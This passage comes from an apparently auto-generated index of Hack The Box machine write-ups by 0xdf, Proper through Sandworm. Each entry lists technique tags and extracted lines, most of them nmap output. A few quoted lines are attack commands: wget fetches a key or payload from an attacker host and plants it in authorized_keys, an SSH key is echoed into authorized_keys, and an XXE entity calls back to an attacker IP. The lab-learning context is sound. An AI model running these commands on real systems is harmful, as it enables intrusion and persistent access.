  - `. I’ll use Python to create a token encrypted with this public key and with no auth on the inner JWT.`
  - `A JWT typically consists of three parts, each base64-encoded, and joined by “.”. The script above generates the header and claims (or payload), but leaves the signature empty.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-20 19:03 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-20 19:04 UTC`
  - `* 2. Server returns encrypted JWT (JWE) token`
  - `* 3. Token is stored and sent as Bearer token for subsequent requests`
  - `The JWT libraries will fail trying to create a JWT with no algorithm, so I’ll have to create it manually. I’ll create a function to do this:`
  - `and spray the encryptionKey as a password against SSH.`

## Proper
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/08/21/htb-proper.html
- Techniques indexées : windows, iis, gobuster, ajax, sqlmap, sqli, keyed-hash, sqli-orderby
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-16 12:45 EDT`
  - `looks like an MD5 hash. I’ll kick this request over to Repeater in Burp to play with.`
  - `broke the site. That’s a good indication there could be SQL injection. However, injection into the`
  - `will fail here because any injection it tries will result in a 500 because of the hash. However, there’s a flag,`
  - `In case that user wants to change (or add new) parameter values, most probably because of some known dependency, he can provide to sqlmap a custom python code with option`
  - `python sqlmap.py`
  - `sqlmap identified the following injection point(s) with a total of 314 HTTP(s) requests:`
  - `scans/nmap-alltcp <IP>`

## Puppy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/27/htb-puppy.html
- Techniques indexées : assume-breach, windows, active-directory, netexec, bloodhound, bloodhound-python, genericwrite, net-rpc
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-21 11:44 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-21 11:45 UTC`
  - `bloodhound-ce-python`
  - `INFO: BloodHound.py for BloodHound Community Edition`
  - `BloodHound-CE Docker`
  - `john-the-ripper recovery.kdbx.hash`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.43 seconds`

## Querier
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/06/22/htb-querier.html
- Techniques indexées : windows, smb, smbclient, olevba, macros, vba, mssql, mssqlclient
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-16 14:03 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-18 15:13 EST`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.55 seconds`
  - `nmap/scripts <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 16.15 seconds`

## Quick
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/08/29/htb-quick.html
- Techniques indexées : ubuntu, gobuster, vhosts, wfuzz, quic, http3, curl, edgeside-include-injection
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-30 14:03 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-30 14:04 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-30 14:28 EDT`
  - `/opt/curl/src/curl`
  - `/opt/curl/src/curl --http3 https://portal.quick.htb/`
  - `I went into Burp and sent the POST request to create a ticket to Burp. I submitted the following POST body:`
  - `ssh2.xsl:<xsl:variable name="cmd"><![CDATA[wget http://<IP>/id_rsa_generated.pub -O /home/sam/.ssh/authorized_keys]]></xsl:variable>`
  - `It takes two args: the hash to compare to, and the wordlist file to loop over. I can test it by adding elisa’s password to a file, and then giving it her hash:`

## Rabbit
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/28/htb-rabbit.html
- Techniques indexées : iis, apache, wamp, feroxbuster, owa, exchange, joomla, complain-management-system
  - `to exploit. This exploit is claiming to also be blind injection. On visiting that URL, there’s a table of orders (it says “Admin View”, even though I’m still a customer role):`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-25 15:36 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-25 15:58 UTC`
  - `sqlmap identified the following injection point(s) with a total of 19 HTTP(s) requests:`
  - `Payload #1 - certutil and nc.exe`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 14.04 seconds`

## Race
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/02/htb-race.html
- Techniques indexées : vulnlab, grav-cms, feroxbuster, phpsysinfo, password-reset, cve-2024-28116, ssti, twig-ssti
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-28 15:54 UTC`
  - `netexec ssh <IP>`
  - `A[Admin access\nas patrick]-->B(<a href='#cve-2024-28116'>CVE-2024-28116</a>);`
  - `- SSTI leading to RCE in versions up to 1.7.45.`
  - `git clone https://github.com/Sommerregen/grav-theme-aerial.git`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63`

## Rainbow
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/07/htb-rainbow.html
- Techniques indexées : vulnlab, windows, feroxbuster, burp-proxy, bof, binary-exploitation, x32dbg, x64dbg
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-30 14:25 UTC`
  - `Win32 Buffer Overflow - SEH Overflows & Egghunters`
  - `buffer (and shortening the As to 656), and confirm that that is the start of the buffer.`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.54 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## RainyDay
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/02/18/htb-rainyday.html
- Techniques indexées : ffuf, subdomain, docker, container, feroxbuster, idor, john, chisel
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-02-09 22:12 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-02-09 22:13 UTC`
  - `This one will skip Burp, and go directly to a SOCKS on localhost 1080, which is just what Chisel is providing. I’ll add a pattern for this proxy for`
  - `proxychains curl`
  - `, that looks like a JWT or a Flask cookie. Given the fact that this web application is written in Flask, I’ll start there.`
  - `Just like with the previous container, secrets is running alpine-python, so I’ll grab a Python reverse shell from`
  - `john 0xdf0xdf.hash`
  - `john santa20.hash`

## Ransom
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/03/15/htb-ransom.html
- Techniques indexées : uhc, type-juggling, ubuntu, php, laravel, feroxbuster, burp, burp-repeater
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-08 11:18 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-08 11:20 UTC`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 8.04 seconds`
  - `scans/nmap-tcpscripts <IP>`

## RE
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/02/01/htb-re.html
- Techniques indexées : vhosts, jekyll, smbclient, smbmap, libreoffice, office, ods, macros
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-26 16:16 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-26 16:18 EST`
  - `Choose one of the below Token\String options to APPLY to current payload:`
  - `waiting in my local host and a Python webserver running. Now I’ll upload my`
  - `Now I just need to get it to target. I’ll start a Python webserver and upload it with powershell:`
  - `I see it, but the next it’s gone. Once it’s gone, I’ll try the webshell, and I have RCE as iis apppool\re:`
  - `<!ENTITY % xxe SYSTEM "//<IP>/xxe" >`
  - `I’ll fire up responder and then upload my zip into the dir:`

## Ready
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/05/15/htb-ready.html
- Techniques indexées : ubuntu, gitlab, cve-2018-19571, ssrf, cve-2018-19585, crlf-injection, burp, redis
  - `uid=998(git) gid=998(git) groups=998(git)`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-09 20:44 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-09 20:45 EDT`
  - `CVE-2018-19571 SSRF`
  - `GET /info/refs?service=git-upload-pack HTTP/1.1`
  - `git://<IP>:80/test/.git`
  - `CVE-2018-19585 - CRLF Injection`
  - `git://[0:0:0:0:0:ffff:127.0.0.1]:6379/test/.git`

## Reaper
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/26/htb-reaper.html
- Techniques indexées : vulnlab, windows, pebear, ghidra, reverse-engineering, bof, pattern-create, x64dbg
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-21 03:45 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-21 03:46 UTC`
  - `Buffer Overflow`
  - `in x64dbg and base64-encode a bunch of “A”s to get a long buffer:`
  - `I’ll generate a payload that’s base64-encoded 88 “A”s and then eight “B”s:`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.45 seconds`

## Rebound
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/03/30/htb-rebound.html
- Techniques indexées : windows, active-directory, domain-controller, netexec, rid-cycle, lookupsid, kerberoast, kerberoast-without-auth
  - `File "/home/oxdf/.local/pipx/venvs/bloodhound/lib/python3.11/site-packages/bloodhound/__init__.py", line 343, in main`
  - `File "/home/oxdf/.local/pipx/venvs/bloodhound/lib/python3.11/site-packages/bloodhound/__init__.py", line 81, in run`
  - `File "/home/oxdf/.local/pipx/venvs/bloodhound/lib/python3.11/site-packages/bloodhound/enumeration/memberships.py", line 843, in enumerate_memberships`
  - `File "/home/oxdf/.local/pipx/venvs/bloodhound/lib/python3.11/site-packages/bloodhound/enumeration/memberships.py", line 183, in enumerate_users`
  - `File "/home/oxdf/.local/pipx/venvs/bloodhound/lib/python3.11/site-packages/bloodhound/ad/utils.py", line 278, in resolve_ad_entry`
  - `File "/home/oxdf/.local/pipx/venvs/bloodhound/lib/python3.11/site-packages/bloodhound/ad/utils.py", line 362, in get_entry_property`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-03-17 19:08 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-03-17 19:09 EDT`

## RedCross
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/04/13/htb-redcross.html
- Techniques indexées : ssh, wfuzz, linux, debian, php, cookies, gobuster, xss
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-16 06:32 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-16 06:33 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-02 10:54 EDT`
  - `, and use my Firefox cookie editing plugin to set the cookie:`
  - `sqlmap identified the following injection point(s) with a total of 354 HTTP(s) requests:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-02 12:33 EDT`
  - `directory I can see from ssh. Since it’s just a subset, I’ll focus on ssh.`
  - `Injection RCE`

## Reddish
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/01/26/htb-reddish.html
- Techniques indexées : node-red, nodejs, tunnel, php, redis, rsync, wildcard, docker
  - `# Nmap 7.70 scan initiated Sat Jul 21 17:28:13 2018 as: nmap -sT -p- --min-rate 5000 -oA nmap/alltcp <IP>`
  - `# Nmap 7.70 scan initiated Sat Jul 21 17:36:56 2018 as: nmap -p 1880 -sC -sV -oA nmap/port1880 <IP>`
  - `So I need to pivot through nodered. I’ll upload a static copy of socat to the box using the Node-Red flow for upload. Now I can use`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2018-07-24 10:57 UTC`
  - `Copy an ssh client to nodered, and ssh back into my kali box with a reverse tunnel.`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2018-07-24 11:19 UTC`
  - `git clone http://github.com/antirez/redis.git`
  - `Exploit to WebShell`

## Redelegate
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/17/htb-redelegate.html
- Techniques indexées : vulnlab, windows, active-directory, feroxbuster, netexec, netexec-bloodhound, keepass, keepass2john
  - `I’ll start the Bloodhound-CE docker instance, and upload the data. I’ll mark marie.curie as owned, and look at outbound control:`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-12 17:37 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-12 17:38 UTC`
  - `hashcat Shared.kdbx.hash seasons`
  - `The following 2 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `To exploit constrained delegation, I’ll configure it on FS01$:`
  - `Nmap scan report for <IP>`

## RedPanda
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/11/26/htb-redpanda.html
- Techniques indexées : spring-boot, ssti, feroxbuster, wfuzz, filter, thymeleaf, burp, burp-repeater
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-21 19:58 UTC`
  - `If I try to enter an SSTI payload like`
  - `I’ll note those credentials, woodenk / RedPandazRule. They work for SSH to the box as the same user, but I don’t need them, and an SSH shell won’t have the`
  - `Injection / XXE File Read`
  - `function. If I control that file, I can use XML external entity (XXE) injection to read files as root (the user running the process).`
  - `. I’ll add an XXE payload:`
  - `finds two open TCP ports, SSH (22) and HTTP (8080):`
  - `Nmap scan report for <IP>`

## Reel
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/11/10/htb-reel.html
- Techniques indexées : ftp, cve-2017-0199, rtf, hta, phishing, ssh, bloodhound, powerview
  - `git clone https://github.com/BloodHoundAD/BloodHound.git`
  - `The fact that the box is using Wordpad to open the files is useful, and explains why CVE-2017-0199 works, but two other RTF bugs, CVE-2017-8759 and CVE-2017-11826 do not.`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-26 14:30 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-26 14:36 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-26 14:37 EDT`
  - `Starting smtp-user-enum v1.2 ( http://pentestmonkey.net/tools/smtp-user-enum )`
  - `python CVE-2017-0199/cve-2017-0199_toolkit.py`
  - `With the document’s prepped, I’ll start a python http.server to serve the hta file, a nc listener to catch my shell, and then send the phish. I’ll use`

## Reel2
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/03/13/htb-reel2.html
- Techniques indexées : windows, gobuster, owa, wallstant, javascript, sprayingtoolkit, phishing, responder
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-29 15:15 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-29 15:58 EST`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 28.98 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `8080/tcp open http Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.2.32)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Registry
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/04/04/htb-registry.html
- Techniques indexées : wfuzz, vhosts, gobuster, zcat, docker, bolt-cms, searchsploit, api
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-10-19 21:57 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-10-19 22:11 EDT`
  - `Apple WebKit - 'JSC::SymbolTableEntry::isWatchable' Heap Buffer Overflow | exploits/multiple/dos/41869.html`
  - `Bolthole Filter 2.6.1 - Address Parsing Buffer Overflow | exploits/multiple/remote/24982.txt`
  - `scans/gobuster-docker-80-root-small`
  - `spawn ssh-add /root/.ssh/id_rsa`
  - `"Identity added: /root/.ssh/id_rsa (/root/.ssh/id_rsa)"`
  - `docker pull docker.registry.htb/bolt-image`

## RegistryTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/02/03/htb-registrytwo.html
- Techniques indexées : ubuntu, ffuf, vhosts, nginx, java, war, feroxbuster, docker
  - `to get the auth token on it’s own, but I can pass it a token and have it do things. With the catalog token, it will list:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-26 08:01 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-26 08:03 EST`
  - `The token auth docs show requesting a token from the following URL:`
  - `/token?service=registry.docker.io&scope=repository:samalba/my-app:pull,push`
  - `'wget <IP>/rce'`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-30 04:06 EST`
  - `finds four open TCP ports, SSH (22) and three HTTPS (443, 5000, 5001):`

## Remote
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/09/05/htb-remote.html
- Techniques indexées : nfs, umbraco, hashcat, nishang, teamviewer, credentials, evil-winrm, oscp-like-v2
  - `Typically with a CMS I would look to upload a webshell. In this case, since I already have a potential RCE exploit, I’ll start there.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-21 15:01 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-21 15:03 EDT`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.43 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Reset
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/15/htb-reset.html
- Techniques indexées : vulnlab, ubuntu, berkeley-r-commands, feroxbuster, burp, burp-proxy, burp-repeater, php
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-03 20:24 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-03 20:25 UTC`
  - `finds five open TCP ports, SSH (22), HTTP (80), and unknown services on 512-514:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.55 seconds`
  - `22/tcp open ssh OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Resolute
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/05/30/htb-resolute.html
- Techniques indexées : smb, smbmap, smbclient, rpcclient, rpc, password-spray, crackmapexec, evil-winrm
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-17 19:53 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-17 19:54 EST`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 8.98 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Resource
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/11/23/htb-resource.html
- Techniques indexées : feroxbuster, ssh, ssh-certificate, phar, webshell, har, bash, bash-glob
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-11-16 16:35 GMT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-11-16 16:37 GMT`
  - `I’m not able to get a non-zip file to upload to the site. Anything I do to try to get a PHP webshell into the raw file results in:`
  - `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIHg8Cudy1ShyYfqzC3ANlgAcW7Q4MoZuezAE8mNFSmx Global SSG SSH Certificate from IT`
  - `finds three open TCP ports, SSH (22, 2222) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.29 seconds`

## Response
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/02/04/htb-response.html
- Techniques indexées : linux, ffuf, subdomain, feroxbuster, burp, burp-repeater, burp-proxy, hmac
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-01-29 02:00 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-01-29 02:01 UTC`
  - `parameter takes the cookie I submit to it and returns the digest for it. What if I try sending a URL as a cookie?`
  - `Burp will see it matches a pattern and forward it to a Python / Flask server I’‘ll write shortly.`
  - `My next thought is to create a JavaScript payload that will read from the FTP server. Borrowing a payload from`
  - `as above, but putting the directory traversal payload in as the`
  - `to load the core dump into GDB. I could then use some reverse engineering to determine the location in memory of the key, and fetch it through GDB.`
  - `I can take the long hex strings into something like Python and get ints, or just use`

## Retired
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/08/13/htb-retired.html
- Techniques indexées : feroxbuster, upload, directory-traversal, file-read, filter, bof, wfuzz, ghidra
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-07-01 19:08 UTC`
  - `Buffer Overflow Fiesability`
  - `Generate Buffer Overflow`
  - `# send exploit via license file upload`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 9.39 seconds`

## Retro
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/06/24/htb-retro.html
- Techniques indexées : vulnlab, windows, active-directory, netexec, rid-cycle, pre-windows-2000, changepasswd-py, certipy
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/smbconnection.py", line 280, in login`
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/smb3.py", line 1091, in login`
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/smb3structs.py", line 460, in isValidAnswer`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-22 19:50 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-22 19:51 UTC`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.46 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## RetroTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/22/htb-retrotwo.html
- Techniques indexées : vulnlab, windows, active-directory, netexec, smbclient, microsoft-access, hashcat, bloodhound
  - `cve-2020-1472-exploit.py impacket`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-18 15:52 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-18 15:53 UTC`
  - `hashcat staff.accdb.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `I’ll load both zip archives into the BloodHound CE docker instance and start by marking ldapreader as owned:`
  - `Updated `cve-2020-1472-exploit.py``
  - `cve-2020-1472-exploit.py bln01 <IP>`

## Return
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/05/htb-return.html
- Techniques indexées : windows, crackmapexec, printer, feroxbuster, ldap, wireshark, evil-winrm, server-operators
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-03 18:28 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-03 18:29 UTC`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 9.23 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`

## Rope
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/05/23/htb-rope.html
- Techniques indexées : directory-traversal, format-string, pwntools, bruteforce, pwn, python, ida, aslr
  - `uid=1001(john) gid=1001(john) groups=1001(john)`
  - `john@rope:/home/john/.ssh$`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-04 10:19 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-04 10:34 EDT`
  - `I could exploit this traversal with`
  - `Aug 31 08:38:22 rope sudo: john : TTY=pts/2 ; PWD=/opt/www ; USER=root ; COMMAND=list`
  - `Aug 31 08:39:58 rope sudo: john : TTY=pts/2 ; PWD=/ ; USER=r4j ; COMMAND=/usr/bin/readlogs`
  - `Aug 31 08:39:58 rope sudo: pam_unix(sudo:session): session opened for user r4j by (uid=0)`

## RopeTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/01/16/htb-ropetwo.html
- Techniques indexées : pwn, python, c, javascript, v8, d8, gef, pwngdb
  - `74 commands loaded for GDB 8.1.0.20180409-git using Python engine 3.6`
  - `found five open TCP ports, SSH (22), HTTP hosting GitLab via NGINX (5000), HTTP via Python (8000), HTTP via NGINX (8060), and unknown (9094):`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-18 06:31 EDT`
  - `git clone https://chromium.googlesource.com/chromium/tools/depot_tools.git`
  - `80 commands loaded for GDB 9.2 using Python engine 3.8`
  - `To interact with this binary, I’ll use a handful of tools. First, I’ll start a Python exploit script. To start, it will just have methods to interact with the various commands in`
  - `Now I’ll start the Python script with the Python debugger (`
  - `, hopefully immediately after my buffer. Because I can read 0x20 bytes beyond the end of my buffer, hopefully I’ll be able to read into the struct, which has the following format:`

## RouterSpace
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/07/09/htb-routerspace.html
- Techniques indexées : ubuntu, android, apk, feroxbuster, apktool, reverse-engineering, android-react-native, react-native
  - `git clone git@github.com:CptGibbon/CVE-2021-3156.git`
  - `Details: https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-08 21:17 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-08 21:19 UTC`
  - `There’s an unintended bypass here that IppSec pointed out - The firewall is only blocking IPv4. So it’s possible to get a shell using IPv6 with a payload like:`
  - `'echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing" >> /home/paul/.ssh/authorized_keys'`
  - `'echo \"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing\" >> /home/paul/.ssh/authorized_keys'`
  - `cve-2021-22555 cve-2021-22555.c oxdf@hacky`

## Runner
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/08/24/htb-runner.html
- Techniques indexées : ffuf, subdomain, teamcity, ubuntu, feroxbuster, cve-2023-42793, authentication-bypass, docker
  - `drwx------ 2 john john 4096 Apr 4 10:24 .ssh`
  - `uid=1001(john) gid=1001(john) euid=0(root) egid=0(root) groups=0(root),1001(john)`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-04-25 10:03 EDT`
  - `In JetBrains TeamCity before 2023.05.4 authentication bypass leading to RCE on TeamCity Server was possible.`
  - `A(Create Token)---->B(Token Returned);`
  - `D-->E[<a href='#connect'>SSH as john</a>];`
  - `1, admin, $2a$07$neV5T/BlEDiMQUs.gM1p4uYl8xl8kvNUo4/8Aja2sAWHAQLWqufye, John, john@runner.htb, 1724361553573, BCRYPT`
  - `I have an SSH key, but no username. tcuser is surely just in the TeamCity container, and my hope is that I can SSH into the host. There’s two ways to recover the username here:`

## RustyKey
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/11/08/htb-rustykey.html
- Techniques indexées : assume-breach, windows, active-directory, netexec, netexec-hosts, netexec-krb5, bloodhound, rusthound-ce
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-10-18 22:43 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-10-18 22:44 UTC`
  - `bloodhound-python`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 8.64 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Safe
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/10/26/htb-safe.html
- Techniques indexées : rop, pwntools, bof, python, exploit, keepass, kpcli, john
  - `/opt/john/run/john MyPasswords.kdbx.john /usr/share/seclists/Passwords/Leaked-Databases/rockyou-30.txt`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-07-27 15:04 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-07-27 15:05 EDT`
  - `That is likely the sign of a buffer overflow vulnerability.`
  - `shows three open ports, ssh on 22, http on 80, and an unknown service on TCP 1337:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Sandworm
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/11/18/htb-sandworm.html
- Techniques indexées : ubuntu, gpg, pgp, feroxbuster, python, flask, ssti, crypto
  - `"SELECT hash FROM tip_submissions WHERE hash = :hash"`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-13 18:00 EST`
